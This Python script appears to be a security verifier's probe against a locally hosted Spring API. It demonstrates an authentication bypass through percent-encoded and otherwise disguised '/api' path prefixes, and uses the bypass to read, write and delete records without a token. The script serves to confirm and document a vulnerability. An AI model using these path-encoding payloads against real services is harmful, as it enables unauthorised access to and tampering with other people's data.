#!/usr/bin/env python3
"""Independent verifier probe: authentication bypass via percent-encoded first path segment.

AuthFilter.shouldNotFilter() compares the *raw* request URI against "/api/" and the exact
anonymous-path set. Spring, however, matches routes on the *decoded* path. Encoding one letter of
the "/api" prefix (e.g. /%61pi) therefore routes a private handler while skipping the filter.
"""
import base64
import http.client
import json
import uuid

HOST, PORT = "127.0.0.1", 18080
out = []


def req(method, path, auth=None, body=None, ct=None, trunc=500):
    c = http.client.HTTPConnection(HOST, PORT, timeout=30)
    h = {"Accept": "application/json"}
    if ct:
        h["Content-Type"] = ct
    if auth:
        h["Authorization"] = auth
    try:
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        raw = r.read()
        return r.status, raw.decode("utf-8", "replace")[:trunc]
    finally:
        c.close()


def show(label, method, path, status, body):
    out.append({"label": label, "method": method, "path": path, "status": status, "body": body[:300]})
    print(f"[{status:>3}] {label:<52} {method:<6} {path:<38} {body[:110]!r}")


PNG = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+aX1kAAAAASUVORK5CYII=")


def multipart(question):
    b = "----bypass" + uuid.uuid4().hex
    parts = []
    for name, value in [("question", question), ("strategy", "staged_agent")]:
        parts.append(f"--{b}\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n{value}\r\n".encode())
    parts.append(f"--{b}\r\nContent-Disposition: form-data; name=\"image\"; filename=\"a.png\"\r\n"
                 f"Content-Type: image/png\r\n\r\n".encode() + PNG + b"\r\n")
    parts.append(f"--{b}--\r\n".encode())
    return b"".join(parts), f"multipart/form-data; boundary={b}"


print("=== A. plain /api/v1 private routes without a token (control) ===")
for method, path in [("GET", "/api/v1/questions"), ("GET", "/api/v1/datasets"),
                     ("GET", "/api/v1/experiments"), ("GET", "/api/v1/strategies"),
                     ("GET", "/api/v1/auth/me")]:
    s, b = req(method, path)
    show("plain " + path, method, path, s, b)

print()
print("=== B. same routes with the '/api' prefix percent-encoded, no token ===")
for method, path in [("GET", "/%61pi/v1/questions"), ("GET", "/%61pi/v1/datasets"),
                     ("GET", "/%61pi/v1/experiments"), ("GET", "/%61pi/v1/strategies"),
                     ("GET", "/%61pi/v1/auth/me"), ("GET", "/%61pi/v1/datasets/records"),
                     ("GET", "/%61pi/v1/health")]:
    s, b = req(method, path)
    show("encoded " + path, method, path, s, b)

print()
print("=== C. other prefix spellings that dodge the '/api/' prefix check ===")
for path in ["/./api/v1/auth/me", "/./api/v1/questions", "/api/./v1/auth/me",
             "/%2fapi/v1/auth/me", "/api%2fv1%2fauth%2fme", "/%61%70%69/v1/auth/me",
             "/api/v1/auth/me%00", "/%61pi/v1/auth/me/", "/%61pi//v1/auth/me"]:
    s, b = req("GET", path)
    show("dodge " + path, "GET", path, s, b)

print()
print("=== D. bad token on an encoded private route (bad tokens must always fail) ===")
for path in ["/api/v1/auth/me", "/%61pi/v1/auth/me"]:
    s, b = req("GET", path, auth="Bearer not-a-real-token")
    show("bad token " + path, "GET", path, s, b)

print()
print("=== E. unauthenticated WRITE through the encoded prefix ===")
marker = "ANON-BYPASS-WRITE-" + uuid.uuid4().hex[:8]
body, ct = multipart(marker)
s, b = req("POST", "/%61pi/v1/questions", body=body, ct=ct)
show("POST encoded questions (anon write)", "POST", "/%61pi/v1/questions", s, b)
anon_id = None
try:
    anon_id = json.loads(b)["id"]
except Exception:
    pass
s, b = req("GET", "/%61pi/v1/questions")
show("GET encoded history (should show the record)", "GET", "/%61pi/v1/questions", s, b)
print("    anonymous write stored id:", anon_id, "marker in history:", marker in b)

s, b = req("POST", "/%61pi/v1/experiments", body=b'{"split":"validation","strategies":["direct_vqa"],"limit":1}',
           ct="application/json")
show("POST encoded experiments (anon 202)", "POST", "/%61pi/v1/experiments", s, b)

print()
print("=== F. is a real bearer required to READ the anonymous record back? ===")
if anon_id:
    s, b = req("GET", f"/api/v1/questions/{anon_id}")
    show("plain GET anon-owned id (no token)", "GET", f"/api/v1/questions/{anon_id}", s, b)
    s, b = req("DELETE", f"/%61pi/v1/questions/{anon_id}")
    show("encoded DELETE anon-owned id (no token)", "DELETE", f"/%61pi/v1/questions/{anon_id}", s, b)

print()
print("=== G. control: an eligible user's token still works on the plain path ===")
s, b = req("POST", "/api/v1/auth/token", body=b'{"email":"verify-student@stu.pku.edu.cn"}',
           ct="application/json")
tok = json.loads(b)["token"]
s, b = req("GET", "/api/v1/auth/me", auth="Bearer " + tok)
show("plain me with valid token", "GET", "/api/v1/auth/me", s, b)

with open("evidence/independent-verifier/probe_bypass.json", "w") as fh:
    json.dump(out, fh, indent=2)
print("\nwrote evidence/independent-verifier/probe_bypass.json")
